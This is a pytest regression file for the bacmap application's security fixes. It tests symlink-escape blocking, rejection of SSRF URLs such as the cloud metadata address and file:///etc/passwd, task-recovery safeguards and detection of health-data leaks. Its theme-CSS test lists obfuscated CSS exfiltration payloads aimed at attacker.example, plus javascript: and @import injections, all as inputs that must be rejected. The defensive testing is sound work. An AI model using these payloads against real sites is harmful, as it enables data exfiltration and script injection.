"""Wave 13 regression tests (S08, S09)."""

from __future__ import annotations

import contextlib
import fcntl
import hashlib
import io
import json
import os
import sqlite3
import subprocess
import sys
import threading
import types
import zipfile
from collections import UserDict, deque
from datetime import UTC, datetime
from pathlib import Path
from types import MappingProxyType, SimpleNamespace
from typing import Any

import pytest

from bacmap.application.errors import Conflict, ValidationFailed
from bacmap.application.plans import (
    PlanService,
    PlanState,
    _analyze_input_paths,
    _custom_pipeline_paths,
    directory_fingerprint,
    path_fingerprint,
    plan_task_id,
)
from bacmap.application.theme_css import validate_theme_css
from bacmap.application.themes import ThemeService
from bacmap.store.migrations import migrate
from bacmap.tasks import gates
from bacmap.tasks.engine import _outcomes, mine_repair, recovery
from bacmap.tasks.engine import dbos_engine as eng
from bacmap.tasks.events import EventLog, EventType
from bacmap.tasks.gates import GateVerdict
from bacmap.tasks.params import AnalyzeParams
from bacmap.tasks.spec import TASKS_MIGRATIONS, Approval, TaskId, TaskState, TaskStatus, TaskType

# ==========================================================================
# Slice S08
# ==========================================================================

def _s08_approval(approver: str = "dr.lee") -> Approval:
    return Approval(
        approver=approver,
        decision="approve",
        signature="sig-w13",
        at=datetime.now(UTC),
    )


def _s08_insert_task(
    db: Path,
    task_id: str,
    *,
    task_type: str = "analyze",
    state: str = "running",
    workflow_id: str | None = None,
) -> None:
    now = datetime.now(UTC).isoformat()
    wf_id = task_id if workflow_id is None else workflow_id
    finished_at = now if state in {"succeeded", "failed", "cancelled"} else ""
    with sqlite3.connect(db) as conn:
        conn.execute(
            "INSERT INTO tasks (task_id, task_type, state, workflow_id,"
            " created_at, updated_at, finished_at)"
            " VALUES (?,?,?,?,?,?,?)",
            (task_id, task_type, state, wf_id, now, now, finished_at),
        )


def _s08_fake_gaxis_modules(
    monkeypatch: pytest.MonkeyPatch,
    calls: list[dict[str, Any]],
) -> None:
    class _FakeGaxisClient:
        def __init__(
            self, url: str, token: str | None = None, timeout_s: float = 900.0
        ) -> None:
            calls.append({"url": url, "token": token, "timeout_s": timeout_s})

        async def __aenter__(self) -> _FakeGaxisClient:
            return self

        async def __aexit__(self, *_args: object) -> None:
            return None

        async def reproduce_chart_code(self, req: Any) -> Any:
            calls[-1]["action"] = "reproduce"
            calls[-1]["code_path"] = req.code_path
            calls[-1]["data_path"] = req.data_path
            return SimpleNamespace(
                level="L3",
                run_status="success",
                failure_reason="",
                outputs=[],
                lint=SimpleNamespace(ok=True),
                model_dump=lambda mode="json": {"ok": True},
            )

        async def ingest_paper(self, req: Any) -> Any:
            calls[-1]["action"] = "ingest"
            calls[-1]["source"] = req.source
            return SimpleNamespace(
                paper_id="paper-1",
                manifest_ids=["m-1"],
                charts_found=1,
                message="ok",
                model_dump=lambda mode="json": {"paper_id": "paper-1"},
            )

    class _FakeReq:
        def __init__(self, **kwargs: Any) -> None:
            for key, value in kwargs.items():
                setattr(self, key, value)

    fake_gaxis = types.ModuleType("gaxis")
    fake_client = types.ModuleType("gaxis.client")
    fake_models = types.ModuleType("gaxis.models")
    fake_tools = types.ModuleType("gaxis.models.tools")
    fake_client.__dict__["GaxisClient"] = _FakeGaxisClient
    fake_tools.__dict__["ReproduceChartCodeRequest"] = _FakeReq
    fake_tools.__dict__["IngestPaperRequest"] = _FakeReq

    monkeypatch.setitem(sys.modules, "gaxis", fake_gaxis)
    monkeypatch.setitem(sys.modules, "gaxis.client", fake_client)
    monkeypatch.setitem(sys.modules, "gaxis.models", fake_models)
    monkeypatch.setitem(sys.modules, "gaxis.models.tools", fake_tools)


# ---------------------------------------------------------------------------
# W13-S08-1: Mine sandbox symlink escape & manifest integrity bypass
# ---------------------------------------------------------------------------


def test_w13_s08_1_record_repair_rejects_symlinks_and_preserves_host_files(
    tmp_path: Path,
) -> None:
    victim_dir = tmp_path / "victim_dir"
    victim_dir.mkdir()
    victim_file = victim_dir / "precious.py"
    victim_file.write_text("# ORIGINAL\n", encoding="utf-8")

    # 1. Symlinked attempt-1.py inside repairs/ must fail closed without touching victim_file
    ws1 = tmp_path / "ws1"
    (ws1 / "repairs").mkdir(parents=True)
    (ws1 / "repairs" / "attempt-1.py").symlink_to(victim_file)
    with pytest.raises(ValueError, match="non-regular repair file"):
        mine_repair.record_repair(
            ws1,
            attempt=1,
            script="# ESCAPED\n",
            diagnosis="d",
            stderr="e",
        )
    assert victim_file.read_text(encoding="utf-8") == "# ORIGINAL\n"

    # 2. Symlinked repairs directory must fail closed without writing into victim_dir
    ws2 = tmp_path / "ws2"
    ws2.mkdir()
    (ws2 / "repairs").symlink_to(victim_dir)
    with pytest.raises(ValueError, match="repairs directory"):
        mine_repair.record_repair(
            ws2,
            attempt=2,
            script="# ESCAPED2\n",
            diagnosis="d",
            stderr="e",
        )
    assert not (victim_dir / "attempt-2.py").exists()
    assert not (victim_dir / "attempt-2.json").exists()

    # 3. Symlinked workspace itself must be rejected
    ws_link = tmp_path / "ws_link"
    ws_link.symlink_to(victim_dir)
    with pytest.raises(ValueError, match="must not be a symlink"):
        mine_repair.record_repair(
            ws_link, attempt=1, script="print(1)\n", diagnosis="d", stderr="e"
        )


def test_w13_s08_1_clean_workspace_and_step_mine_repair_block_symlink_escape(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "home"
    home.mkdir()
    victim_dir = tmp_path / "victim_dir"
    victim_dir.mkdir()
    victim_file = victim_dir / "keep.txt"
    victim_file.write_text("KEEP", encoding="utf-8")
    secret_json = tmp_path / "host_secret.json"
    secret_json.write_text(
        json.dumps({"schema": {"secret_table": ["ssn", "password_hash"]}}),
        encoding="utf-8",
    )

    # _clean_mine_workspace removes symlinked repairs without touching external target
    ws1 = home / "workspaces" / ("a" * 32)
    ws1.mkdir(parents=True)
    (ws1 / "repairs").symlink_to(victim_dir)
    eng._clean_mine_workspace(ws1)
    assert not (ws1 / "repairs").exists() and not (ws1 / "repairs").is_symlink()
    assert victim_file.read_text(encoding="utf-8") == "KEEP"

    # Real repairs/ retains regular logs while unlinking poisoned symlink entries
    ws2 = home / "workspaces" / ("b" * 32)
    (ws2 / "repairs").mkdir(parents=True)
    (ws2 / "repairs" / "attempt-1.py").write_text("print(1)\n", encoding="utf-8")
    (ws2 / "repairs" / "attempt-2.py").symlink_to(victim_file)
    eng._clean_mine_workspace(ws2)
    assert (ws2 / "repairs" / "attempt-1.py").is_file()
    assert not (ws2 / "repairs" / "attempt-2.py").is_symlink()
    assert victim_file.read_text(encoding="utf-8") == "KEEP"

    # _step_mine_repair ignores symlinked context.json (no secret leak) and
    # fails closed on poisoned repairs/
    ws3 = home / "workspaces" / ("c" * 32)
    (ws3 / "repairs").mkdir(parents=True)
    (ws3 / "context.json").symlink_to(secret_json)
    (ws3 / "repairs" / "attempt-1.py").symlink_to(victim_file)

    captured_prompts: list[str] = []

    class _FakeCfg:
        def resolve(self, _purpose: str) -> object:
            return object()

    class _FakeGw:
        def __init__(self, _cfg: Any) -> None:
            pass

        def structured(
            self, _purpose: str, prompt: str, _model: Any, **_kw: Any
        ) -> mine_repair.MineRepairOutput:
            captured_prompts.append(prompt)
            return mine_repair.MineRepairOutput(diagnosis="fix", script="print('fixed')\n")

    import bacmap.agent.llm.endpoints as ep_mod
    import bacmap.agent.llm.gateway as gw_mod

    monkeypatch.setattr(ep_mod, "load_llm_config", lambda *_a, **_kw: _FakeCfg())
    monkeypatch.setattr(gw_mod, "LlmGateway", _FakeGw)

    repair_fn = getattr(eng._step_mine_repair, "__wrapped__", eng._step_mine_repair)
    out = repair_fn(
        {
            "home": str(home),
            "task_id": "c" * 32,
            "objective": "obj",
            "script": "1/0",
        },
        {"stderr": "ZeroDivisionError"},
        1,
    )
    assert out["ok"] is False
    assert captured_prompts and "password_hash" not in captured_prompts[0]
    assert victim_file.read_text(encoding="utf-8") == "KEEP"


def test_w13_s08_1_finalize_mine_approval_rejects_symlinked_script_and_injected_symlinks(
    tmp_path: Path,
) -> None:
    home = tmp_path / "home"
    tid = "d" * 32
    ws = home / "workspaces" / tid
    ws.mkdir(parents=True)
    (ws / "analysis.py").write_text("print('ok')\n", encoding="utf-8")
    (ws / "result.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    manifest = _outcomes._build_mine_manifest(
        ws,
        script_text="print('ok')\n",
        sandbox_image="docker://python:3.12-slim",
        command=["python", "analysis.py"],
    )
    _outcomes.store_task_manifest(home, tid, manifest)

    # 1. Symlinked analysis.py pointing to identical external script must fail closed
    ext_script = tmp_path / "ext_analysis.py"
    ext_script.write_text("print('ok')\n", encoding="utf-8")
    (ws / "analysis.py").unlink()
    (ws / "analysis.py").symlink_to(ext_script)
    state, msg = _outcomes._finalize_mine_approval(home, tid, _s08_approval())
    assert state is TaskState.FAILED and "symlink" in msg
    (ws / "analysis.py").unlink()
    (ws / "analysis.py").write_text("print('ok')\n", encoding="utf-8")

    # 2. Injected symlink artifact in workspace must fail closed
    secret = tmp_path / "secret.csv"
    secret.write_text("x,y\n", encoding="utf-8")
    (ws / "leak.csv").symlink_to(secret)
    state, msg = _outcomes._finalize_mine_approval(home, tid, _s08_approval())
    assert state is TaskState.FAILED and "symlink" in msg
    (ws / "leak.csv").unlink()

    # 3. Clean workspace still passes approval
    state, msg = _outcomes._finalize_mine_approval(home, tid, _s08_approval())
    assert state is TaskState.SUCCEEDED and "dr.lee" in msg


# ---------------------------------------------------------------------------
# W13-S08-2: _step_gaxis_action ADR-16 remote URL & protected-home path confinement
# ---------------------------------------------------------------------------


def test_w13_s08_2_gaxis_blocks_remote_urls_and_protected_home_paths(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "home"
    (home / "data").mkdir(parents=True)
    secret_db = home / "data" / "bacmap.sqlite"
    secret_db.write_text("SENSITIVE", encoding="utf-8")
    secret_cfg = home / "config.toml"
    secret_cfg.write_text("key='secret'", encoding="utf-8")
    ext_code = tmp_path / "chart.py"
    ext_code.write_text("print('chart')\n", encoding="utf-8")
    ext_data = tmp_path / "table.csv"
    ext_data.write_text("a,b\n1,2\n", encoding="utf-8")

    calls: list[dict[str, Any]] = []
    _s08_fake_gaxis_modules(monkeypatch, calls)
    monkeypatch.setattr(eng, "_progress", lambda *_a: None)
    gaxis_fn = getattr(eng._step_gaxis_action, "__wrapped__", eng._step_gaxis_action)

    # 1. Public, unspecified, link-local IMDS, and non-HTTP URLs rejected by ADR-16
    for bad_url in (
        "http://8.8.8.8/mcp",
        "http://0.0.0.0:8770/mcp",
        "http://169.254.169.254/latest/meta-data",
        "file:///etc/passwd",
    ):
        monkeypatch.setenv("BACMAP_GAXIS_URL", bad_url)
        out = gaxis_fn(
            {
                "home": str(home),
                "task_id": "e" * 32,
                "gaxis_action": "reproduce",
                "manifest_id": "m1",
                "code_path": str(ext_code),
                "data_path": str(ext_data),
            }
        )
        assert out["status"] == "FAILED"
        assert "ADR-16" in out["message"]
    assert calls == []

    # 2. Loopback URL with protected <home> code_path / data_path / symlink rejected
    monkeypatch.setenv("BACMAP_GAXIS_URL", "http://127.0.0.1:8770/mcp")
    out_cfg = gaxis_fn(
        {
            "home": str(home),
            "task_id": "e" * 32,
            "gaxis_action": "reproduce",
            "manifest_id": "m1",
            "code_path": str(secret_cfg),
            "data_path": str(ext_data),
        }
    )
    assert out_cfg["status"] == "FAILED" and "rejected" in out_cfg["message"]

    out_db = gaxis_fn(
        {
            "home": str(home),
            "task_id": "e" * 32,
            "gaxis_action": "reproduce",
            "manifest_id": "m1",
            "code_path": str(ext_code),
            "data_path": str(secret_db),
        }
    )
    assert out_db["status"] == "FAILED" and "rejected" in out_db["message"]

    link_to_db = tmp_path / "sneaky.csv"
    link_to_db.symlink_to(secret_db)
    out_link = gaxis_fn(
        {
            "home": str(home),
            "task_id": "e" * 32,
            "gaxis_action": "reproduce",
            "manifest_id": "m1",
            "code_path": str(ext_code),
            "data_path": str(link_to_db),
        }
    )
    assert out_link["status"] == "FAILED" and "rejected" in out_link["message"]

    # Local ingest source pointing into protected home must also be rejected
    out_ingest_secret = gaxis_fn(
        {
            "home": str(home),
            "task_id": "e" * 32,
            "gaxis_action": "ingest",
            "source": str(secret_db),
        }
    )
    assert out_ingest_secret["status"] == "FAILED" and "rejected" in out_ingest_secret["message"]
    assert calls == []

    # 3. Valid loopback URL + external files (reproduce) and DOI (ingest) succeed
    out_ok_repro = gaxis_fn(
        {
            "home": str(home),
            "task_id": "e" * 32,
            "gaxis_action": "reproduce",
            "manifest_id": "m1",
            "code_path": str(ext_code),
            "data_path": str(ext_data),
        }
    )
    assert out_ok_repro["status"] == "SUCCEEDED"

    out_ok_doi = gaxis_fn(
        {
            "home": str(home),
            "task_id": "e" * 32,
            "gaxis_action": "ingest",
            "source": "10.1099/mgen.0.000001",
            "gaxis_mode": "kb_first",
        }
    )
    assert out_ok_doi["status"] == "SUCCEEDED"
    assert len(calls) == 2


# ---------------------------------------------------------------------------
# W13-S08-3: recovery.py fail-open, unbound split-brain, and TOCTOU clobber
# ---------------------------------------------------------------------------


def test_w13_s08_3_recovery_fails_closed_and_guards_unbound_and_finalizing_tasks(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "home"
    home.mkdir()
    tasks_db = home / "tasks.sqlite"
    dbos_db = home / "dbos.sqlite"
    migrate(tasks_db, TASKS_MIGRATIONS)

    t_cancelled = "1" * 32
    t_unbound = "2" * 32
    t_finalizing = "3" * 32
    t_active = "4" * 32

    _s08_insert_task(tasks_db, t_cancelled, state="cancelled")
    _s08_insert_task(tasks_db, t_unbound, state="running", workflow_id="")
    _s08_insert_task(tasks_db, t_finalizing, task_type="curate", state="running")
    _s08_insert_task(tasks_db, t_active, state="running")
    now = datetime.now(UTC).isoformat()
    with sqlite3.connect(tasks_db) as conn:
        conn.execute(
            "INSERT INTO approval_finalizations (task_id, task_type, approver, signature,"
            " manifest_sha256, status, created_at, updated_at)"
            " VALUES (?,'curate','alice','sig','h','pending',?,?)",
            (t_finalizing, now, now),
        )

    with sqlite3.connect(dbos_db) as conn:
        conn.execute(
            "CREATE TABLE workflow_status (workflow_uuid TEXT, status TEXT,"
            " executor_id TEXT DEFAULT 'local', application_version TEXT)"
        )
        conn.executemany(
            "INSERT INTO workflow_status VALUES (?, 'PENDING', 'local', 'v-old')",
            [(t_cancelled,), (t_unbound,), (t_finalizing,), (t_active,)],
        )

    triggered: list[str] = []
    monkeypatch.setattr(recovery, "_current_app_version", lambda: "v-new")
    monkeypatch.setattr(
        "dbos.DBOS._recover_pending_workflows",
        lambda ids: triggered.extend(ids),
    )

    # 1. Only the genuinely bound running task (t_active) is adopted
    adopted = recovery.adopt_stale_pending_workflows(dbos_db, tasks_db=tasks_db)
    assert adopted == 1
    assert triggered == ["local"]
    with sqlite3.connect(dbos_db) as conn:
        vers = dict(
            conn.execute(
                "SELECT workflow_uuid, application_version FROM workflow_status"
            ).fetchall()
        )
    assert vers == {
        t_cancelled: "v-old",
        t_unbound: "v-old",
        t_finalizing: "v-old",
        t_active: "v-new",
    }

    # 2. Corrupt/unreadable tasks.sqlite fails closed (0 adopted)
    with sqlite3.connect(dbos_db) as conn:
        conn.execute("UPDATE workflow_status SET application_version = 'v-old'")
    bad_tasks = tmp_path / "corrupt_tasks.sqlite"
    bad_tasks.write_bytes(b"NOT A SQLITE FILE" * 64)
    assert recovery.adopt_stale_pending_workflows(dbos_db, tasks_db=bad_tasks) == 0

    # 3. _mark_stuck_tasks_failed protects pending approval_finalizations & rebound workflow_id
    assert recovery._mark_stuck_tasks_failed(tasks_db, [(t_finalizing, "absent")]) == []
    with sqlite3.connect(tasks_db) as conn:
        assert (
            conn.execute(
                "SELECT state FROM tasks WHERE task_id = ?", (t_finalizing,)
            ).fetchone()[0]
            == "running"
        )

    # Simulate concurrent resume re-binding workflow_id from '' to t_unbound before update
    with sqlite3.connect(tasks_db) as conn:
        conn.execute(
            "UPDATE tasks SET workflow_id = ? WHERE task_id = ?",
            (t_unbound, t_unbound),
        )
    assert (
        recovery._mark_stuck_tasks_failed(
            tasks_db,
            [(t_unbound, "unbound")],
            expected_workflows={t_unbound: ""},
        )
        == []
    )
    with sqlite3.connect(tasks_db) as conn:
        assert (
            conn.execute(
                "SELECT state FROM tasks WHERE task_id = ?", (t_unbound,)
            ).fetchone()[0]
            == "running"
        )

    # 4. Single-task DB where the sole engine-managed task crashed with workflow_id=''
    #    (has events row from submit/resume) is also excluded from stale adoption.
    solo_home = tmp_path / "solo"
    solo_home.mkdir()
    solo_tasks = solo_home / "tasks.sqlite"
    solo_dbos = solo_home / "dbos.sqlite"
    migrate(solo_tasks, TASKS_MIGRATIONS)
    t_solo = "9" * 32
    _s08_insert_task(solo_tasks, t_solo, state="running", workflow_id="")
    with sqlite3.connect(solo_tasks) as conn:
        conn.execute(
            "INSERT INTO events (event_id, type, occurred_at, actor, task_id,"
            " data_class, payload_json) VALUES (?,?,?,?,?,?,?)",
            ("ev-1", "task.submitted", now, "resume", t_solo, 0, '{"resumed": true}'),
        )
    with sqlite3.connect(solo_dbos) as conn:
        conn.execute(
            "CREATE TABLE workflow_status (workflow_uuid TEXT, status TEXT,"
            " executor_id TEXT DEFAULT 'local', application_version TEXT)"
        )
        conn.execute(
            "INSERT INTO workflow_status VALUES (?, 'PENDING', 'local', 'v-old')",
            (t_solo,),
        )
    assert recovery.adopt_stale_pending_workflows(solo_dbos, tasks_db=solo_tasks) == 0


# ---------------------------------------------------------------------------
# W13-S08-4: wait_record_task non-404 re-raise & fallback failure terminalization
# ---------------------------------------------------------------------------


def test_w13_s08_4_wait_record_task_reraises_non_404_and_terminalizes_fallback_errors(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "home"
    home.mkdir()
    db = home / "tasks.sqlite"
    migrate(db, TASKS_MIGRATIONS)
    tid1 = TaskId("5" * 32)
    tid2 = TaskId("6" * 32)
    _s08_insert_task(db, str(tid1), task_type="record", state="running")
    _s08_insert_task(db, str(tid2), task_type="record", state="running")
    fake_engine: Any = SimpleNamespace(home=home)

    step_calls: list[dict[str, Any]] = []

    def _raise_locked(_wf_id: str) -> Any:
        raise sqlite3.OperationalError("database is locked")

    monkeypatch.setattr("dbos.DBOS.retrieve_workflow", _raise_locked)
    monkeypatch.setattr(
        eng,
        "_step_record",
        lambda p: step_calls.append(p) or {"status": "SUCCEEDED"},
    )
    with pytest.raises(sqlite3.OperationalError, match="locked"):
        eng.wait_record_task(
            fake_engine,
            tid1,
            {"kind": "isolate_delete", "isolate_id": "ISO-1"},
            "admin",
        )
    assert step_calls == []

    # Genuine workflow-not-found fallback: exception in _step_record marks task FAILED
    def _raise_not_found(_wf_id: str) -> Any:
        raise KeyError("workflow not found")

    def _raise_cas(_params: dict[str, Any]) -> dict[str, Any]:
        raise ValueError("CAS version mismatch")

    monkeypatch.setattr("dbos.DBOS.retrieve_workflow", _raise_not_found)
    monkeypatch.setattr(eng, "_step_record", _raise_cas)

    out = eng.wait_record_task(
        fake_engine,
        tid2,
        {"kind": "isolate_delete", "isolate_id": "ISO-2"},
        "admin",
    )
    assert out["status"] == "FAILED"
    assert "CAS version mismatch" in str(out["message"])
    with sqlite3.connect(db) as conn:
        row = conn.execute(
            "SELECT state, message, finished_at FROM tasks WHERE task_id = ?",
            (str(tid2),),
        ).fetchone()
    assert row[0] == "failed"
    assert "CAS version mismatch" in row[1]
    assert row[2] != ""


# ---------------------------------------------------------------------------
# W13-S08-5: _step_run_reanalyze overrides inherited BACMAP_TAXONOMY_VALIDATION
# ---------------------------------------------------------------------------


def test_w13_s08_5_step_run_reanalyze_overrides_inherited_taxonomy_env_in_dag(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import bacmap.workflow.runner as wf_runner

    home = tmp_path / "home"
    home.mkdir()
    deployed = eng._deploy_for_home(home)
    fasta = home / "inputs" / "S1.fasta"
    fasta.parent.mkdir(parents=True)
    fasta.write_text(">c1\n" + "ACGT" * 200 + "\n", encoding="utf-8")
    (deployed / "config" / "samples.tsv").write_text(
        "sample\tspecies\tR1\tR2\tlongread\tassembly\tisolate\tplatform\tchecksum\n"
        f"S1\tSAL\t\t\t\t{fasta}\tS1\tfasta\t\n",
        encoding="utf-8",
    )

    tid_off = "7" * 32
    run_off = home / "results" / "runs" / tid_off
    run_off.mkdir(parents=True)
    (run_off / ".bacmap_pipeline.json").write_text(
        json.dumps(
            {
                "schema": "bacmap.pipeline_runtime/1",
                "pipeline_name": "fast-surveillance",
                "enabled_modules": [
                    "input_samples",
                    "qc",
                    "assembly",
                    "species",
                    "mlst",
                    "amr",
                    "report",
                ],
                "compiled_config": {
                    "annotation": False,
                    "taxonomy_validation": False,
                    "species_escalation": False,
                },
            }
        ),
        encoding="utf-8",
    )

    tid_on = "8" * 32
    run_on = home / "results" / "runs" / tid_on
    run_on.mkdir(parents=True)
    (run_on / ".bacmap_pipeline.json").write_text(
        json.dumps(
            {
                "schema": "bacmap.pipeline_runtime/1",
                "pipeline_name": "full",
                "enabled_modules": [
                    "input_samples",
                    "qc",
                    "assembly",
                    "species",
                    "taxonomy_validate",
                    "mlst",
                    "amr",
                    "report",
                ],
                "compiled_config": {
                    "annotation": False,
                    "taxonomy_validation": True,
                    "species_escalation": True,
                },
            }
        ),
        encoding="utf-8",
    )

    class _NoopArb:
        def heavy_step(self) -> contextlib.AbstractContextManager[None]:
            return contextlib.nullcontext()

    captured: list[dict[str, str]] = []

    def _cap_retry(
        _runner: Any,
        _targets: Any,
        _cores: Any,
        _ov: Any,
        _home: Any,
        _tid: Any,
        _params: Any,
        env_overrides: dict[str, str] | None = None,
        **_kw: Any,
    ) -> Any:
        captured.append(dict(env_overrides or {}))
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    monkeypatch.setattr(eng, "_memory_arbiter_for", lambda _h: _NoopArb())
    monkeypatch.setattr(eng, "_run_targets_with_retry", _cap_retry)

    re_fn = getattr(eng._step_run_reanalyze, "__wrapped__", eng._step_run_reanalyze)
    re_fn(
        {"home": str(home), "task_id": tid_off, "samples": ["S1"], "steps": ["mlst"]},
        {"run_dir": str(run_off), "base_run_id": "run-1", "base_task_id": "0" * 32},
    )
    re_fn(
        {"home": str(home), "task_id": tid_on, "samples": ["S1"], "steps": ["mlst"]},
        {"run_dir": str(run_on), "base_run_id": "run-2", "base_task_id": "0" * 32},
    )

    assert captured[0]["BACMAP_TAXONOMY_VALIDATION"] == "0"
    assert captured[0]["BACMAP_SPECIES_ESCALATION"] == "0"
    assert captured[1]["BACMAP_TAXONOMY_VALIDATION"] == "1"
    assert captured[1]["BACMAP_SPECIES_ESCALATION"] == "1"

    # Real snakemake -n DAG must NOT schedule taxonomy_validate even when host env sets =1
    env = wf_runner._env_with_src()
    env["BACMAP_TAXONOMY_VALIDATION"] = "1"
    env.update(captured[0])
    target = str(run_off / "S1" / "report" / "S1_summary.json")
    proc = subprocess.run(
        [
            "snakemake",
            "-s",
            str(deployed / "Snakefile"),
            "-n",
            "-p",
            "--cores",
            "1",
            target,
            "--config",
            f"workdir=results/runs/{tid_off}",
            f"project_root={home}",
        ],
        cwd=str(deployed),
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    assert "rule taxonomy_validate:" not in proc.stdout
    assert "taxonomy/validation.json" not in proc.stdout

# ==========================================================================
# Slice S09
# ==========================================================================

def _s09_theme_manifest(**overrides: object) -> dict[str, object]:
    data: dict[str, object] = {
        "schema": "bacmap.theme/1",
        "id": "ocean",
        "name": "Ocean",
        "description": "Deep sea",
        "author": "test",
        "version": "1.0.0",
        "color_scheme": "dark",
        "order": 10,
        "swatch": "#005577",
    }
    data.update(overrides)
    return data


def _s09_theme_zip(
    css: str = ':root[data-theme="ocean"] { --bg: #001122; color-scheme: dark; }',
    manifest: dict[str, object] | None = None,
) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("theme.json", json.dumps(manifest or _s09_theme_manifest()))
        zf.writestr("theme.css", css)
    return buf.getvalue()


class _s09_DummyEngine:
    def __init__(self, *, fail_on_call: int | None = None) -> None:
        self.submitted: list[str] = []
        self.fail_on_call = fail_on_call
        self._call_count = 0

    def submit(
        self,
        task_type: TaskType,
        params: Any,
        submitted_by: str,
        *,
        task_id: TaskId | None = None,
    ) -> TaskId:
        _ = (task_type, params, submitted_by)
        idx = self._call_count
        self._call_count += 1
        if self.fail_on_call is not None and idx == self.fail_on_call:
            raise RuntimeError("transient engine failure")
        tid = TaskId(str(task_id or "0" * 32))
        self.submitted.append(str(tid))
        return tid

    def status(self, task_id: TaskId) -> TaskStatus:
        raise NotImplementedError(task_id)

    def resolve_task_id(self, prefix: str) -> TaskId:
        raise NotImplementedError(prefix)

    def cancel(self, task_id: TaskId) -> None:
        raise NotImplementedError(task_id)

    def approve(self, task_id: TaskId, approval: Approval) -> None:
        raise NotImplementedError((task_id, approval))


def _s09_valid_strain(**extra: Any) -> dict[str, Any]:
    rec: dict[str, Any] = {
        "strain_id": "S1",
        "features": {
            "species": "Salmonella",
            "isolation_date": "2026-01-15",
            "sample_source": "food",
            "province": "Zhejiang",
        },
    }
    rec.update(extra)
    return rec


# ---------------------------------------------------------------------------
# W13-S09-1: theme_css.py ADR-16 egress bypasses & themes.py confinement/get
# ---------------------------------------------------------------------------


def test_w13_s09_1_theme_css_blocks_whatwg_c0_tab_lf_var_url_funcs_and_selector_urls() -> None:
    bad_payloads = (
        ':root[data-theme="ocean"] { --u: "ht\\9 tps://attacker.example/exfil"; '
        "background-image: image-set(var(--u) 1x); }",
        ':root[data-theme="ocean"] { --u: "\\1 https://attacker.example/exfil"; '
        "background-image: image-set(var(--u) 1x); }",
        ':root[data-theme="ocean"] { --u: "/\\a /attacker.example/exfil"; '
        "background-image: image-set(var(--u) 1x); }",
        ':root[data-theme="ocean"] { --u: "/api/v1/auth/logout"; '
        "background-image: image-set(var(--u) 1x); }",
        ':root[data-theme="ocean"] { background-image: src(var(--u)); }',
        ':root[data-theme="ocean"] { background-image: cross-fade(50% env(--u), 50% red); }',
        ':root[data-theme="ocean"] { background-image: image-set(("relative.png") 1x); }',
        ':root[data-theme="ocean"] { --u: "java\\9 script:alert(1)"; }',
        ':root[data-theme="ocean"] { --u: "ws\\9 ://attacker.example/s"; }',
        ':root[data-theme="ocean"][x=url(https://attacker.example/x)] { color: red; }',
    )
    for css in bad_payloads:
        with pytest.raises(ValidationFailed):
            validate_theme_css(css, "ocean")

    # Valid local data:/fragment URLs and type() inside image-set() remain allowed
    validate_theme_css(
        ':root[data-theme="ocean"] { '
        'background-image: image-set(url("data:image/png;base64,AAA") 1x type("image/png")); '
        "color: var(--fg); }",
        "ocean",
    )


def test_w13_s09_1_themes_install_confinement_symlink_parent_and_get_css_check(
    tmp_path: Path,
) -> None:
    # 1) Refuses symlinked $BACMAP_HOME/themes pointing outside home
    home_sym = tmp_path / "home_sym"
    home_sym.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (home_sym / "themes").symlink_to(outside)

    with pytest.raises(ValidationFailed):
        ThemeService(home_sym).install(_s09_theme_zip())
    assert list(outside.iterdir()) == []

    # 2) Preserves valid installation when home itself sits under a symlinked parent
    real_parent = tmp_path / "real_parent"
    real_parent.mkdir()
    link_parent = tmp_path / "link_parent"
    link_parent.symlink_to(real_parent)
    home_under_link = link_parent / "home"
    home_under_link.mkdir()

    svc_ok = ThemeService(home_under_link)
    installed = svc_ok.install(_s09_theme_zip())
    assert installed.id == "ocean"
    assert svc_ok.get("ocean") is not None

    # 3) ThemeService.get() must return None if theme.css is missing or tampered
    bad_home = tmp_path / "bad_home"
    tdir = bad_home / "themes" / "ocean"
    tdir.mkdir(parents=True)
    (tdir / "theme.json").write_text(
        json.dumps(_s09_theme_manifest()), encoding="utf-8"
    )
    svc_bad = ThemeService(bad_home)
    assert svc_bad.get("ocean") is None

    (tdir / "theme.css").write_text(
        "@import url('https://attacker.example/x.css');", encoding="utf-8"
    )
    assert svc_bad.get("ocean") is None
    assert svc_bad.list() == []


# ---------------------------------------------------------------------------
# W13-S09-2: gates.py D4 PHI bypasses (depth > 16, top-level, Mapping, NaN)
# ---------------------------------------------------------------------------


def test_w13_s09_2_baseline_release_blocks_deep_top_level_mapping_cycle_and_nan(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr("bacmap.config.debug_mode", lambda *_a, **_kw: False)

    # 1) Valid baseline candidate still passes
    valid_res = gates.evaluate_baseline_release({"strains": [_s09_valid_strain()]})
    assert valid_res.verdict is GateVerdict.PASS

    # 2) Depth > 16 D4 PHI fails closed (REJECT)
    deep: dict[str, Any] = {"patient_id": "P-99999"}
    for _ in range(18):
        deep = {"wrap": deep}
    res_deep = gates.evaluate_baseline_release(
        {"strains": [_s09_valid_strain(nested=deep)]}
    )
    assert res_deep.verdict is GateVerdict.REJECT
    assert any("d4_leak:S1:" in p for p in res_deep.details["problems"])

    # 3) Top-level and excluded D4 PHI fails closed on non-v2 candidates
    res_top = gates.evaluate_baseline_release(
        {
            "patient_id": "P-1",
            "excluded": [{"strain_id": "S2", "patient_phone": "13800138000"}],
            "strains": [_s09_valid_strain()],
        }
    )
    assert res_top.verdict is GateVerdict.REJECT
    assert any("d4_leak:manifest:" in p for p in res_top.details["problems"])

    # 4) MappingProxyType, UserDict, and deque containers are scanned
    for extra in (
        {"meta": MappingProxyType({"patient_name": "Alice"})},
        {"meta": UserDict({"hospital": "Mercy"})},
        {"meta": deque([{"symptoms": "fever"}])},
    ):
        res_container = gates.evaluate_baseline_release(
            {"strains": [_s09_valid_strain(**extra)]}
        )
        assert res_container.verdict is GateVerdict.REJECT
